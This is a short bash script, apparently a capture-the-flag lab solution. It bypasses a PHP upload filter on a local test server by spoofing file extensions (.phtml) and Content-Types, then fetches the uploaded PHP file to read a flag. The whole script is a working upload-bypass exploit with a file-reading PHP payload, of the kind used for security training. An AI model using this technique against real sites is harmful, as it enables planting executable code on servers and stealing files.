#!/usr/bin/env bash
# 19 File upload from a Kali terminal: curl -F lets you choose the filename and the Content-Type independently.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
P=http://localhost:5007
echo "<?php echo file_get_contents(__DIR__ . '/../upload_flag.txt'); ?>" > /tmp/wk/shell.php
curl -s -F 'avatar=@/tmp/wk/shell.php;filename=shell.php;type=image/png' $P/upload.php; echo "   <- .php"
curl -s -F 'avatar=@/tmp/wk/shell.php;filename=shell.phtml;type=text/plain' $P/upload.php; echo "   <- text/plain"
curl -s -F 'avatar=@/tmp/wk/shell.php;filename=shell.phtml;type=image/png' $P/upload.php; echo "   <- .phtml + image/png"
curl -s $P/uploads/shell.phtml | tee /tmp/wk/w19; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w19 | head -1)"
